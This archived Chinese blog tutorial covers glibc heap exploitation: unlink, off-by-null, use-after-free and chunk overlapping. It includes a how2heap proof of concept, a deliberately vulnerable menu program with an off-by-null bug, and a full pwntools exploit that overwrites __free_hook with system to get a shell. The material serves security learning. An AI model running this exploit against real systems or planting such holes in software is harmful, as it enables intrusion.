---
title: 堆利用-1
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/61329
published_at: '2023-03-28'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- 学习记录
- 堆
- 堆利用
summary: unlink、off-by-one、UAF、Chunk Extend and Overlapping
license: 版权归原作者所有
content_hash: sha256:27e996844d0c77b59eafacafec7ae78cccc3e6bedafbfa97983e3af7191c8ed7
---

> **原文标题**：堆利用-1
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/61329>
> **发布日期**：2023-03-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

四个基础漏洞，其他利用方式大多要用到它们

# unlink

**unlink宏**

```c
#define unlink(AV, P, BK, FD) {                                            \
    if (__builtin_expect (chunksize(P) != prev_size (next_chunk(P)), 0))      \
      malloc_printerr ("corrupted size vs. prev_size");			      \
    FD = P->fd;								      \
    BK = P->bk;								      \
    if (__builtin_expect (FD->bk != P || BK->fd != P, 0))		      \
      malloc_printerr ("corrupted double-linked list");			      \
    else {								      \
        FD->bk = BK;							      \
        BK->fd = FD;							      \
        if (!in_smallbin_range (chunksize_nomask (P))			      \
            && __builtin_expect (P->fd_nextsize != NULL, 0)) {		      \
	    if (__builtin_expect (P->fd_nextsize->bk_nextsize != P, 0)	      \
		|| __builtin_expect (P->bk_nextsize->fd_nextsize != P, 0))    \
	      malloc_printerr ("corrupted double-linked list (not small)");   \
            if (FD->fd_nextsize == NULL) {				      \
                if (P->fd_nextsize == P)				      \
                  FD->fd_nextsize = FD->bk_nextsize = FD;		      \
                else {							      \
                    FD->fd_nextsize = P->fd_nextsize;			      \
                    FD->bk_nextsize = P->bk_nextsize;			      \
                    P->fd_nextsize->bk_nextsize = FD;			      \
                    P->bk_nextsize->fd_nextsize = FD;			      \
                  }							      \
              } else {							      \
                P->fd_nextsize->bk_nextsize = P->bk_nextsize;		      \
                P->bk_nextsize->fd_nextsize = P->fd_nextsize;		      \
              }								      \
          }								      \
      }									      \
}
```

对于非largebin来说有两次检查

可以看到`unlink()`函数首先检查当前 chunk 的 size 和下一个 chunk 的 prev_size 是否相等。

```c
if (chunksize (p) != prev_size (next_chunk (p)))
  malloc_printerr ("corrupted size vs. prev_size");
```

检查后一个 chunk 的 bk 和前一个 chunk 的 fd 是否指向当前 chunk

```c
if (__builtin_expect (FD->bk != p || BK->fd != p, 0))
  malloc_printerr ("corrupted double-linked list");
```

## 利用

**本节只是简要的过一遍流程,这部分知识网上很全,学习过程中一定要注意讲解中提到的指针和地址的区别(虽然指针和地址其实是一个东西)**

我们先假设伪造了一个 fake chunk 可以成功利用 unlink。这时我们可以通过溢出的方式将某个 chunk 的 prev_size 改写成这个 chunk 到 fake chunk 的距离，并将 size 的 P 位改成 0，然后对该 chunk 进行`free()`，就触发了后向合并，此时会对 fake chunk 进行 unlink。

我们如何利用 unlink 呢？我们伪造的 fake chunk 需要满足`FD->bk == p && BK->fd == p`，才能让`FD->bk = BK;BK->fd = FD;`。如果我们有一个指向 fake chunk 的指针的地址时好像就有办法了。我们先设指向 fake chunk 的指针为`ptr`，然后构造一个这样的 fake chunk：

```c
fd = &ptr-0x18;
bk = &ptr-0x10;
```

此时的FD和BK:

```c
FD == &ptr-0x18;
BK == &ptr-0x10;
```

在 unlink 执行检查时，发现满足条件，成功通过检查：

```c
FD->bk == *(&ptr-0x18+0x18) == p;
BK->fd == *(&ptr-0x10+0x10) == p;
```

执行 unlink，最后`ptr`指向`&ptr-0x18`处的位置：

```c
// FD->bk = BK
// *(&ptr-0x10+0x10) = &ptr-0x10;
ptr = &ptr-0x10;
// BK->fd = FD
// *(&ptr-0x10+0x10) = &ptr-0x18
ptr = &ptr-0x18
```

从利用原理不难看出,利用的一个前提是我们要能够知道该堆块指针的地址(最好是在bss段)

自己粗糙地画了一幅图,是全部操作完成后的示意图

![](./images/01.webp)

可以看到本来指向heap地ptr1指针,指向了自己地址的-0x18处

 关于指针加减法

其实&ptr1-0x18这类写法是不正确的，这样写真正代表的意思是ptr1的地址加上0x18*sizeof(&ptr1所指向的类型)

一定要这样写的话应该是(long long)&ptr1-0x18

---

还有一些特殊的利用中

会使用

```c
p->fd=p;
p->bk=p;
```

来绕过unlink检测

---

***重点!!!:***

unlink过程中使用的chunk地址**是chunk真实起始地址**,而不是用户可用区域地址,

但是**程序**变量中存储的一般是**用户可用区域指针**,所以大多时候都需要用到fake chunk(单纯只是要绕过检查的话不用)

所以一定要在真实chunk后立即伪造一个chunk紧跟其后(记得绕过`chunksize (p) != prev_size (next_chunk (p))`),并修改触发unlink的那个chunk,使得最终被unlink的chunk是这个伪造的chunk,那么其计算得到的伪真实地址其实就是真正的用户可用地址,从而与全局变量相对应

unlink后新产生的chunk会被链入unsorted bin

---

# off—by—one

off-by-one 是指单字节缓冲区溢出，这种漏洞的产生往往与边界验证不严和字符串操作有关，当然也不排除写入的 size 正好就只多了一个字节的情况。其中边界验证不严通常包括

- 使用循环语句向堆块中写入数据时，循环的次数设置错误（这在 C 语言初学者中很常见）导致多写入了一个字节。
- 字符串操作不合适

其又分为两种

1. **off-by-one**
2. **off-by-null**

其中第一类包含第二类,比赛中遇到的更多是第二类

此处重点学习一下off-by-null的利用

## 2.29以前

2.29以前，利用off by null只需要：

1. chunk A已被释放，且可以unlink
2. 伪造C.prevsize, 并且off by null覆盖prev_inuse为0

那么在释放chunk C时就可打出后向合并，从而造成合并后的chunk ABC 和chunk B重叠。

![](./images/02.png)

## 2.29及以后

2.29及以后,free中新增了

```c
/* consolidate backward */
if (!prev_inuse(p)) {
  prevsize = prev_size (p);
  size += prevsize;
  p = chunk_at_offset(p, -((long) prevsize)); // 获取前一块chunk
  if (__glibc_unlikely (chunksize(p) != prevsize)) // 新加的检查。前一块chunk的size和prevsize要相等。
    malloc_printerr ("corrupted size vs. prev_size while consolidating");
  unlink_chunk (av, p);
}
```

因此如果是off by one的任意字节写，那么可以把A.size伪造成A.size+B.size。但是仅仅是写0字节就没有办法直接伪造成功。

因此需要**伪造一个chunk p，这样就很容易可以绕过chunksize(p) != prevsize检查**。

但由于是伪造的chunk，所以需要手动构造fd、bk以满足unlink的条件。

### 构造unlink条件的思路

如果可以得到堆地址就可以直接在堆上构造fake double-linked list。

大多数情况下得不到堆地址就可以通过堆机制残留下来的堆地址做部分写入来构造 fake double-linked list。这个过程中存在以下两个难点。

#### 难点1 多写入的0字节

off by null默认会多写入一个0字节，意味着，最少要覆盖2字节。比如要部分写fd时，read最少读入一个字节，实际因为off by null还会多追加1个0字节，这样fd的低第2位为\x00，即0x????00??。很多情况下，因为低第2字节不完全可控(aslr)，所以我们希望只部分写1个字节。

#### 难点2 保存fd指针

从unsortedbin 双向链表里面取出来一个chunk时，fd指针会被破坏。

### 爆破法

公开的高版本off by null利用方法大多是用的爆破法。这里介绍how2heap的思路，其他爆破法的主要思路和how2heap的做法类似，此处不一一展开。

这个方法所谓爆破主要体现在1/16爆破目标chunk的倒数第4个十六进制位为0,后3位可控

因为tcache的存在,其实就是要求heap基址结束为0xf000

#### 思路

伪造一个chunk p，其中size按布局来调整。

通过largebin的fd_nextsize，bk_nextsize指针来同时伪造p->fd, p->bk。通过unsortedbin的fd，bk指针来做部分写入，改为p。

为了解决难点1，通过堆布局使得 chunk p （即做unlink的chunk）的地址为 0x?????0??。然后再1/16的概率爆破成0x????00??。这样做可以方便在部分写入时，很容易写成p。

为了解决难点2，通过把unsortedbin整理到largebin的方式来保存fd指针。

#### 布局

![](./images/03.webp)

目标是free victim可以合并p：

1. p满足unlink条件构造。即 b<->p<->a 双向链表（不需要设置 b->bk和a->fd）
2. p.size == victim.prev_size

#### 具体流程

##### 步骤1 申请chunk，低第2字节对齐

依次申请上图几个chunk。

注意，要让目标chunk即prev低第2字节为00. 即0x????00??。低3位可控，爆破第4位为0，1/16概率。

最终 fake p的低2字节是0x0010。

##### 步骤2设置fake chunk，p->fd=a，p->bk=b, p.size=0x501

依次free a, b, prev。完成unsortedbin: prev->b->a布局。

申请大chunk，把三个chunk放到largebin中。其中b->fd=a被保留下来???

根据size排序 largebin: b->prev->a。

取出prev，则prev->fd_nextsize=a，prev->bk_nextsize=b完成布局。

因为p = prev+0x10，所以p->fd = a, p->bk = b

##### 步骤3设置b->fd=p

完成第2步后，largebin: b->a.

此时b->fd=a。取出b并部分写fd指针为p。因为p的低第2字节是\x00，所以这里可以正常覆盖\x10\x00。

##### 步骤4设置a->bk=p

取出a，再次放到unsortedbin中，再放入victim。此时unsortedbin: victim->a

再次取出a，部分写bk指针为p。此处同步骤3。

至此完成unlink条件的构造。

##### 步骤5 伪造prev_size和prev_inuse

把victim申请回来,再伪造prev_size, off by null填充size 的prev_inuse位。(how2heap中是在步骤2伪造prev_size，实际上在这里伪造，顺带覆盖prev_inuse更符合实际操作，不过这也无伤大雅)

最后free victim触发合并。

#### 详细代码

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <assert.h>

int main()
{
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);

    puts("Welcome to poison null byte!");
    puts("Tested in Ubuntu 20.04 64bit.");
    puts("This technique can be used when you have an off-by-one into a malloc'ed region with a null byte.");

    puts("Some of the implementation details are borrowed from https://github.com/StarCross-Tech/heap_exploit_2.31/blob/master/off_by_null.c\n");

    // step1: allocate padding
    puts("Step1: allocate a large padding so that the fake chunk's addresses's lowest 2nd byte is \\x00");
    void *tmp = malloc(0x1);
    void *heap_base = (void *)((long)tmp & (~0xfff));
    printf("heap address: %p\n", heap_base);
    size_t size = 0x10000 - ((long)tmp&0xffff) - 0x20;
    printf("Calculate padding chunk size: 0x%lx\n", size);
    puts("Allocate the padding. This is required to avoid a 4-bit bruteforce because we are going to overwrite least significant two bytes.");
    void *padding= malloc(size);

    // step2: allocate prev chunk and victim chunk
    puts("\nStep2: allocate two chunks adjacent to each other.");
    puts("Let's call the first one 'prev' and the second one 'victim'.");
    void *prev = malloc(0x500);
    void *victim = malloc(0x4f0);
    puts("malloc(0x10) to avoid consolidation");
    malloc(0x10);
    printf("prev chunk: malloc(0x500) = %p\n", prev);
    printf("victim chunk: malloc(0x4f0) = %p\n", victim);

    // step3: link prev into largebin
    puts("\nStep3: Link prev into largebin");
    puts("This step is necessary for us to forge a fake chunk later");
    puts("The fd_nextsize of prev and bk_nextsize of prev will be the fd and bck pointers of the fake chunk");
    puts("allocate a chunk 'a' with size a little bit smaller than prev's");
    void *a = malloc(0x4f0);
    printf("a: malloc(0x4f0) = %p\n", a);
    puts("malloc(0x10) to avoid consolidation");
    malloc(0x10);
    puts("allocate a chunk 'b' with size a little bit larger than prev's");
    void *b = malloc(0x510);
    printf("b: malloc(0x510) = %p\n", b);
    puts("malloc(0x10) to avoid consolidation");
    malloc(0x10);

    puts("\nCurrent Heap Layout\n"
         "    ... ...\n"
         "padding\n"
         "    prev Chunk(addr=0x??0010, size=0x510)\n"
         "  victim Chunk(addr=0x??0520, size=0x500)\n"
         " barrier Chunk(addr=0x??0a20, size=0x20)\n"
         "       a Chunk(addr=0x??0a40, size=0x500)\n"
         " barrier Chunk(addr=0x??0f40, size=0x20)\n"
         "       b Chunk(addr=0x??0f60, size=0x520)\n"
         " barrier Chunk(addr=0x??1480, size=0x20)\n");

    puts("Now free a, b, prev");
    free(a);
    free(b);
    free(prev);
    puts("current unsorted_bin:  header <-> [prev, size=0x510] <-> [b, size=0x520] <-> [a, size=0x500]\n");

    puts("Allocate a huge chunk to enable sorting");
    malloc(0x1000);
    puts("current large_bin:  header <-> [b, size=0x520] <-> [prev, size=0x510] <-> [a, size=0x500]\n");

    puts("This will add a, b and prev to largebin\nNow prev is in largebin");
    printf("The fd_nextsize of prev points to a: %p\n", ((void **)prev)[2]+0x10);
    printf("The bk_nextsize of prev points to b: %p\n", ((void **)prev)[3]+0x10);

    // step4: allocate prev again to construct fake chunk
    puts("\nStep4: Allocate prev again to construct the fake chunk");
    puts("Since large chunk is sorted by size and a's size is smaller than prev's,");
    puts("we can allocate 0x500 as before to take prev out");
    void *prev2 = malloc(0x500);
    printf("prev2: malloc(0x500) = %p\n", prev2);
    puts("Now prev2 == prev, prev2->fd == prev2->fd_nextsize == a, and prev2->bk == prev2->bk_nextsize == b");
    assert(prev == prev2);

    puts("The fake chunk is contained in prev and the size is smaller than prev's size by 0x10");
    puts("So set its size to 0x501 (0x510-0x10 | flag)");
    ((long *)prev)[1] = 0x501;
    puts("And set its prev_size(next_chunk) to 0x500 to bypass the size==prev_size(next_chunk) check");
    *(long *)(prev + 0x500) = 0x500;
    printf("The fake chunk should be at: %p\n", prev + 0x10);
    puts("use prev's fd_nextsize & bk_nextsize as fake_chunk's fd & bk");
    puts("Now we have fake_chunk->fd == a and fake_chunk->bk == b");

    // step5: bypass unlinking
    puts("\nStep5: Manipulate residual pointers to bypass unlinking later.");
    puts("Take b out first by allocating 0x510");
    void *b2 = malloc(0x510);
    printf("Because of the residual pointers in b, b->fd points to a right now: %p\n", ((void **)b2)[0]+0x10);
    printf("We can overwrite the least significant two bytes to make it our fake chunk.\n"
            "If the lowest 2nd byte is not \\x00, we need to guess what to write now\n");
    ((char*)b2)[0] = '\x10';
    ((char*)b2)[1] = '\x00';  // b->fd <- fake_chunk
    printf("After the overwrite, b->fd is: %p, which is the chunk pointer to our fake chunk\n", ((void **)b2)[0]);

    puts("To do the same to a, we can move it to unsorted bin first"
            "by taking it out from largebin and free it into unsortedbin");
    void *a2 = malloc(0x4f0);
    free(a2);
    puts("Now free victim into unsortedbin so that a->bck points to victim");
    free(victim);
    printf("a->bck: %p, victim: %p\n", ((void **)a)[1], victim);
    puts("Again, we take a out and overwrite a->bck to fake chunk");
    void *a3 = malloc(0x4f0);
    ((char*)a3)[8] = '\x10';
    ((char*)a3)[9] = '\x00';
    printf("After the overwrite, a->bck is: %p, which is the chunk pointer to our fake chunk\n", ((void **)a3)[1]);
    // pass unlink_chunk in malloc.c:
    //      mchunkptr fd = p->fd;
    //      mchunkptr bk = p->bk;
    //      if (__builtin_expect (fd->bk != p || bk->fd != p, 0))
    //          malloc_printerr ("corrupted double-linked list");
    puts("And we have:\n"
         "fake_chunk->fd->bk == a->bk == fake_chunk\n"
         "fake_chunk->bk->fd == b->fd == fake_chunk\n"
         );

    // step6: add fake chunk into unsorted bin by off-by-null
    puts("\nStep6: Use backward consolidation to add fake chunk into unsortedbin");
    puts("Take victim out from unsortedbin");
    void *victim2 = malloc(0x4f0);
    printf("%p\n", victim2);
    puts("off-by-null into the size of vicim");
    /* VULNERABILITY */
    ((char *)victim2)[-8] = '\x00';
    /* VULNERABILITY */

    puts("Now if we free victim, libc will think the fake chunk is a free chunk above victim\n"
            "It will try to backward consolidate victim with our fake chunk by unlinking the fake chunk then\n"
            "add the merged chunk into unsortedbin."
            );
    printf("For our fake chunk, because of what we did in step4,\n"
            "now P->fd->bk(%p) == P(%p), P->bk->fd(%p) == P(%p)\n"
            "so the unlink will succeed\n", ((void **)a3)[1], prev, ((void **)b2)[0], prev);
    free(victim);
    puts("After freeing the victim, the new merged chunk is added to unsorted bin"
            "And it is overlapped with the prev chunk");

    // step7: validate the chunk overlapping
    puts("Now let's validate the chunk overlapping");
    void *merged = malloc(0x100);
    printf("merged: malloc(0x100) = %p\n", merged);
    memset(merged, 'A', 0x80);
    printf("Now merged's content: %s\n", (char *)merged);

    puts("Overwrite prev's content");
    memset(prev2, 'C', 0x80);
    printf("merged's content has changed to: %s\n", (char *)merged);

    assert(strstr(merged, "CCCCCCCCC"));
}
```

#### 一个问题

在步骤3中是这样描述的

> 把victim申请回来。再伪造prev_size, off by null填充size 的prev_inuse位。

但实际上我们的目标是修改victim的prev_inuse位和prev_size,这是要通过victim的上一个相邻chunk做到的

但在这个prev是已经布置好了的,显然再次操作prev会破坏prev的结构

所以个人认为在这里是存在一些问题的,即不对应实操环境

##### 解决方案

解决也简单

原本的步骤2prev放入之前就应该已经完成构造victim的prev_size并修改prev_inuse位

此后除最后的free外不再对victim进行操作

至于步骤3中设置a->bk,额外再申请一个chunk辅助即可

### 爆破法(改进版)

在上述基础上,如果程序读取输入时**不会将 `\n`替换`\x00`**，也能做不爆破的利用。(不是很懂为什么要这个条件,按照个人理解不满足这个条件也是可以的)

**重点就是利用向低地址合并来规避unsorted取出时对fd的破坏**

#### 思路

伪造一个chunk p，其中size按布局来调整。

通过unsortedbin构造p->fd, p->bk。利用unsortedbin+ 部分写构造出 fd->bk=p 、bk->fd=p。

同时解决难点1和难点2：通过后向(低地址)合并，**把构造好的fd和bk指针保留下来**。这样从unsortedbin中取出来时，就不会破坏这个fd。并且fd存在于chunk内部而不是紧接着chunk metedata，这样就可以部分写入1个0字节到fd。

#### 大体布局

![](./images/04.webp)

目标是让H1可以合并C0：

1. C0满足unlink条件构造。即 D<->C0<->A 双向链表 （不需要设置 D->bk和A->fd）
2. C0. size == H1.prev_size

#### 具体流程

##### 步骤1 申请chunk 最低字节对齐

申请A, barrier，B0 , C0，barrier，H0，D，barrier。其中C0就是要伪造的chunk p，地址对齐为0x00结尾,无需爆破。

```py
# step1 P&0xff = 0
add(0,0x418, "A"*0x100) #0 A = P->fd
add(1,0x108) #1 barrier
add(2,0x438, "B0"*0x100) #2 B0 helper
add(3,0x438, "C0"*0x100) #3 C0 = P , P&0xff = 0
add(4,0x108,'4'*0x100) #4 barrier
add(5, 0x488, "H"*0x100) # H0. helper for write bk->fd. vitcim chunk.
add(6,0x428, "D"*0x100) # 6 D = P->bk
add(7,0x108) # 7 barrier
```

##### 步骤2 设置C0->fd=A，C0->bk=D，C0.size=0x551

释放A, C0, D。此时unsortedbin: D->C0->A。

通过释放B0，让B0和C0合并成BC，从而保存构造好fake chunk指针：C0->fd、C0->bk。

发生改变的地方用红色标出。之前的改变用绿色标出。

![](./images/05.webp)

申请B1，分割BC。B1.size = B0.size+0x20， 此时可以把C0的size改成0x551。

![](./images/06.webp)

再把剩下的C1、 D、 A申请回来。

```py
# step 2 use unsortedbin to set p->fd =A , p->bk=D
delete(0) # A
delete(3) # C0
delete(6) # D
# unsortedbin: D-C0-A   C0->FD=A
delete(2) # merge B0 with C0. preserve p->fd p->bk

add(2, 0x458, 'a' * 0x438 + p64(0x551)[:-2])  # put A,D into largebin, split BC. use B1 to set p->size=0x551

# recovery
add(3,0x418)  # C1 from ub
add(6,0x428)  # bk  D  from largebin
add(0,0x418,"0"*0x100)  # fd    A from largein
```

##### 步骤3 设置A->bk=p

释放A 、C1，此时unsortedbin: C1->A。再取出A、C1，就可以部分写A->bk 为 C0。

```py
# step3 use unsortedbin to set fd->bk
# partial overwrite fd -> bk
delete(0) # A=P->fd
delete(3) # C1
# unsortedbin: C1-A ,   A->BK = C1
add(0, 0x418, 'a' * 8)  # 2 partial overwrite bk    A->bk = p
add(3, 0x418)
```

##### 步骤4 设置B->fd=p

释放C1，D，此时unsortedbin: D->C1。

![](./images/07.webp)

再释放H，让H和D合并成HD，这样就可以保存构造好的D->fd 。

![](./images/08.webp)

通过H1部分写D->fd为C0。这样做的好处在于可以只部分写1个0字节，即解决难点1。

![](./images/09.webp)

此时就已经完成了unlink条件的构造。

最后再把剩下的内容申请出来。

```py
# step4 use ub to set bk->fd
delete(3) # C1
delete(6) # D=P->bk
# ub-D-C1    D->FD = C1
delete(5) # merge D with H, preserve D->fd
add(6,0x500-8, '6'*0x488 + p64(0x431)) # H1. bk->fd = p, partial write \x00

add(3, 0x3b0) # recovery
```

##### 步骤5 伪造prev_size和prev_inuse

最后通过H1上方的barrier，off by null设置H1.prev_size = 0x550, H1.prev_inuse=0。就完成了最终布局。

![](./images/10.webp)

释放H1，则完成overlap。

```py
# step5 off by null
edit(4, 0x100*'4' + p64(0x550))# off by null, set fake_prev_size = 0x550, prev inuse=0
delete(6) # merge H1 with C0. trigger overlap C0,4,6
```

overlap之后就是常规的leak libc，打tcache。

#### demo代码

```c
#include<stdio.h>
struct chunk{
    long *point;
    unsigned int size;
}chunks[9];

void add()
{
    unsigned int index=0;
    unsigned int size=0;
    puts("Index:");
    scanf("%d",&index);
    if(index>=9)
    {
        puts("wrong index!");
        exit(0);
    }
    if(chunks[index].point)
    {
        puts("already exist!");
        return ;
    }

    puts("Size:");
    scanf("%d",&size);
    chunks[index].point=malloc(size);
    chunks[index].size=size;

    if(!chunks[index].point)
    {
        puts("malloc error!");
        exit(0);
    }

    char *p=chunks[index].point;
    puts("Content:");
    p[read(0,chunks[index].point,chunks[index].size)]=0;
}
void show()
{
    unsigned int index=0;
    puts("Index:");
    scanf("%d",&index);
    if(index>=9)
    {
        puts("wrong index!");
        exit(0);
    }
    if(!chunks[index].point)
    {
        puts("It's blank!");
        exit(0);
    }
    puts(chunks[index].point);
}
void edit()
{
    unsigned int index;
    puts("Index:");
    scanf("%d",&index);
    if(index>=9)
    {
        puts("wrong index!");
        exit(0);
    }
    if(!chunks[index].point)
    {
        puts("It's blank!");
        exit(0);
    }
    char *p=chunks[index].point;
    puts("Content:");
    p[read(0,chunks[index].point,chunks[index].size)]=0;
}
void delete()
{
    unsigned int index;
    puts("Index:");
    scanf("%d",&index);
    if(index>=9)
    {
        puts("wrong index!");
        exit(0);
    }
    if(!chunks[index].point)
    {
        puts("It's blank!");
        exit(0);
    }

    free(chunks[index].point);
    chunks[index].point=0;
    chunks[index].size=0;
}
void menu()
{
    puts("(1) add a chunk");
    puts("(2) show content");
    puts("(3) edit a chunk");
    puts("(4) delete a chunk");
    puts(">");
}

void init()
{
    setvbuf(stdin,0,2,0);
    setvbuf(stdout,0,2,0);
    setvbuf(stderr,0,2,0);

}
void main()
{
    init();
    unsigned int choice;
    puts("Welcome to new school note.");
    while(1)
    {
        menu();
        scanf("%d",&choice);
        switch(choice)
        {
            case 1:
                add();
                break;
            case 2:
                show();
                break;
            case 3:
                edit();
                break;
            case 4:
                delete();
                break;
            default:
                exit(0);
        }
    }

}
```

#### 完整exp(glibc2.31，ubuntu20.04)

```py
# encoding=utf-8
from pwn import *
context(log_level = 'debug', arch = 'amd64', os = 'linux')

# functions for quick script
s       = lambda data               :p.send(data)
sa      = lambda delim,data         :p.sendafter(delim, data)
sl      = lambda data               :p.sendline(data)
sla     = lambda delim,data         :p.sendlineafter(delim, data)
r       = lambda numb=4096,timeout=2:p.recv(numb, timeout=timeout)
ru      = lambda delims, drop=True  :p.recvuntil(delims, drop) # by default, drop is set to false
irt     = lambda                    :p.interactive()
# misc functions
uu32    = lambda data   :u32(data.ljust(4, '\x00'))
uu64    = lambda data   :u64(data.ljust(8, '\x00')) # to get 8 byte addr
leak    = lambda name,addr :log.success('{} = {:#x}'.format(name, addr))
# gdb debug
def z(a=''):
    if local:
        gdb.attach(p,a)
        if a == '':
            raw_input()

# basic config
local = 1

elf_path    = "off_by_null_raw"
#libc       = ELF('libc-2.31.so')

elf     = ELF(elf_path)
libc    = elf.libc

def start():
    global p
    if local:
        p = process(elf_path)
    else:
        p = remote('127.0.0.1',10005)

def choice(elect):
    sla('>',str(elect) )

def choose_idx(idx):
    sla("Index:\n", str(idx))

def add(index,size, content='A'):
    choice(1)
    choose_idx(index)
    sla("Size:", str(size))
    sa("Content:", content)

def edit(index,content,full=False):
    choice(3)
    choose_idx(index)
    sa("Content:", content)

def show(index):
    choice(2)
    choose_idx(index)

def delete(index):
    choice(4)
    choose_idx(index)

start()
# =============================================
# step1 P&0xff = 0
add(0,0x418, "A"*0x100) #0 A = P->fd
add(1,0x108) #1 barrier
add(2,0x438, "B0"*0x100) #2 B0 helper
add(3,0x438, "C0"*0x100) #3 C0 = P , P&0xff = 0
add(4,0x108,'4'*0x100) #4 barrier
add(5, 0x488, "H"*0x100) # H0. helper for write bk->fd. vitcim chunk.
add(6,0x428, "D"*0x100) # 6 D = P->bk
add(7,0x108) # 7 barrier

# =============================================
# step 2 use unsortedbin to set p->fd =A , p->bk=D
delete(0) # A
delete(3) # C0
delete(6) # D
# unsortedbin: D-C0-A   C0->FD=A
delete(2) # merge B0 with C0. preserve p->fd p->bk

add(2, 0x458, 'a' * 0x438 + p64(0x551)[:-2])  # put A,D into largebin, split BC. use B1 to set p->size=0x551

# recovery
add(3,0x418)  # C1 from ub
add(6,0x428)  # bk  D  from largebin
add(0,0x418,"0"*0x100)  # fd    A from largein

# =============================================
# step3 use unsortedbin to set fd->bk
# partial overwrite fd -> bk
delete(0) # A=P->fd
delete(3) # C1
# unsortedbin: C1-A ,   A->BK = C1
add(0, 0x418, 'a' * 8)  # 2 partial overwrite bk    A->bk = p
add(3, 0x418)

# =============================================
# step4 use ub to set bk->fd
delete(3) # C1
delete(6) # D=P->bk
# ub-D-C1    D->FD = C1
delete(5) # merge D with H, preserve D->fd
add(6,0x500-8, '6'*0x488 + p64(0x431)) # H1. bk->fd = p, partial write \x00

add(3, 0x3b0) # recovery

# =============================================
# step5 off by null
edit(4, 0x100*'4' + p64(0x550))# off by null, set fake_prev_size = 0x550, prev inuse=0
delete(6) # merge H1 with C0. trigger overlap C0,4,6

# =============================================
# step6 overlap
show(4)
add(6,0x438) # put libc to chunk 4
# z()
show(4) # libc
libc_addr = uu64(r(6))
libc_base = libc_addr -  0x1ecbe0
leak('libc_base', libc_base)
leak('libc_addr', libc_addr)

delete(6) # consolidate
add(6, 0x458, 0x438*'6'+p64(0x111)) # fix size for chunk 4. 6 overlap 4

delete(7) # tcache
delete(4) # tcache

edit(6, 0x438*'6'+p64(0x111)+p64(libc_base+libc.sym['__free_hook'])) # set 4->fd= __free_hook
# z()

add(7,0x108,'/bin/sh\x00')
add(4,0x108)
edit(4, p64(libc_base+libc.sym['system']))
z()
delete(7)

irt()
```

# UAF

uaf 漏洞产生的主要原因是释放了一个堆块后，并没有将该指针置为 NULL，这样导致该指针处于悬空的状态，同样被释放的内存如果被恶意构造数据，就有可能会被利用。

- 内存块被释放后，其对应的指针被设置为 NULL ， 然后再次使用，自然程序会崩溃。
- 内存块被释放后，其对应的指针没有被设置为 NULL ，然后在它下一次被使用之前，没有代码对这块内存块进行修改，那么程序很有可能可以正常运转。
- 内存块被释放后，其对应的指针没有被设置为 NULL，但是在它下一次使用之前，有代码对这块内存进行了修改，那么当程序再次使用这块内存时，就很有可能会出现奇怪的问题。

而我们一般所指的 **Use After Free** 漏洞主要是后两种。此外，**我们一般称被释放后没有被设置为 NULL 的内存指针为 dangling pointer。**

# Chunk Extend and Overlapping

chunk extend 是堆漏洞的一种常见利用手法，通过 extend 可以实现 chunk overlapping 的效果。这种利用方法需要以下的时机和条件：

- 程序中存在基于堆的漏洞
- 漏洞可以控制 chunk header 中的数据

## 原理

chunk extend 技术能够产生的原因在于 ptmalloc 在对堆 chunk 进行操作时使用的各种宏。

在 ptmalloc 中，获取 chunk 块大小的操作如下

```
/* Get size, ignoring use bits */
#define chunksize(p) (chunksize_nomask(p) & ~(SIZE_BITS))

/* Like chunksize, but do not mask SIZE_BITS.  */
#define chunksize_nomask(p) ((p)->mchunk_size)
```

一种是直接获取 chunk 的大小，不忽略掩码部分，另外一种是忽略掩码部分。

在 ptmalloc 中，**获取下一 chunk 块**地址的操作如下

```
/* Ptr to next physical malloc_chunk. */
#define next_chunk(p) ((mchunkptr)(((char *) (p)) + chunksize(p)))
```

即使用**当前块指针加上当前块大小。**

在 ptmalloc 中，**获取前一个 chunk** 信息的操作如下

```
/* Size of the chunk below P.  Only valid if prev_inuse (P).  */
#define prev_size(p) ((p)->mchunk_prev_size)

/* Ptr to previous physical malloc_chunk.  Only valid if prev_inuse (P).  */
#define prev_chunk(p) ((mchunkptr)(((char *) (p)) - prev_size(p)))
```

即通过 **malloc_chunk->prev_size 获取前一块大小**，然后使用本 chunk 地址减去所得大小。

在 ptmalloc，**判断当前 chunk 是否是 use** 状态的操作如下：

```
#define inuse(p)
    ((((mchunkptr)(((char *) (p)) + chunksize(p)))->mchunk_size) & PREV_INUSE)
```

即**查看下一 chunk 的 prev_inuse 域**，而下一块地址又如我们前面所述是根据当前 chunk 的 size 计算得出的。

通过上面几个宏可以看出，ptmalloc 通过 chunk header 的数据判断 chunk 的使用情况和对 chunk 的前后块进行定位。简而言之，chunk extend 就是通过控制 size 和 pre_size 域来实现跨越块操作从而导致 overlapping 的。

与 chunk extend 类似的还有一种称为 chunk shrink 的操作。。
